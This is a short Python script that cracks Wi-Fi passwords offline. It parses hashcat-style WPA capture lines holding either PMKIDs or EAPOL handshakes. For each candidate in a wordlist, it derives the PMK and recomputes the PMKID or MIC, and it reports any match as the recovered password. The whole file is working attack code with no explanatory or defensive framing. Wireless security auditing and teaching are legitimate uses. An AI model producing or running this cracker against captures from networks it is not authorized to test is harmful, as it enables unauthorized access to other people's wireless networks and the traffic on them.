
import sys, hmac, hashlib

def prf512(key, data):
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(key, b"Pairwise key expansion" + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]

def check_wpa2(fields, pw):
    mic = bytes.fromhex(fields[2])
    ap = bytes.fromhex(fields[3]); sta = bytes.fromhex(fields[4])
    ssid = bytes.fromhex(fields[5])
    anonce = bytes.fromhex(fields[6])
    eapol = bytearray(bytes.fromhex(fields[7]))
    snonce = bytes(eapol[17:49])
    pmk = hashlib.pbkdf2_hmac("sha1", pw, ssid, 4096, 32)
    p = min(ap, sta) + max(ap, sta) + min(anonce, snonce) + max(anonce, snonce)
    kck = prf512(pmk, p)[:16]
    saved = bytes(eapol[81:97])
    eapol[81:97] = b"\x00" * 16
    calc = hmac.new(kck, bytes(eapol), hashlib.sha1).digest()[:16]
    eapol[81:97] = saved
    return calc == mic

def check_pmkid(fields, pw):
    pmkid = bytes.fromhex(fields[2])
    ap = bytes.fromhex(fields[3]); sta = bytes.fromhex(fields[4]); ssid = bytes.fromhex(fields[5])
    pmk = hashlib.pbkdf2_hmac("sha1", pw, ssid, 4096, 32)
    return hmac.new(pmk, b"PMK Name" + ap + sta, hashlib.sha1).digest()[:16] == pmkid

def main():
    path, wl = sys.argv[1], sys.argv[2]
    lines = [l.strip() for l in open(path, encoding="utf-8", errors="ignore") if l.strip().startswith("WPA*")]
    words = [w.rstrip(b"\r\n") for w in open(wl, "rb")]
    print("lines=%d words=%d" % (len(lines), len(words)))
    for ln in lines:
        f = ln.split("*")
        kind = "PMKID" if f[1] == "01" else "EAPOL"
        print("%s ssid=%r ap=%s sta=%s" % (kind, bytes.fromhex(f[5]).decode("utf-8", "ignore"), f[3], f[4]))
        hit = None
        for w in words:
            ok = check_pmkid(f, w) if f[1] == "01" else check_wpa2(f, w)
            if ok:
                hit = w; break
        print("   => %s" % (("PASSWORD FOUND: %s" % hit.decode("utf-8", "ignore")) if hit else "no match in wordlist"))

main()
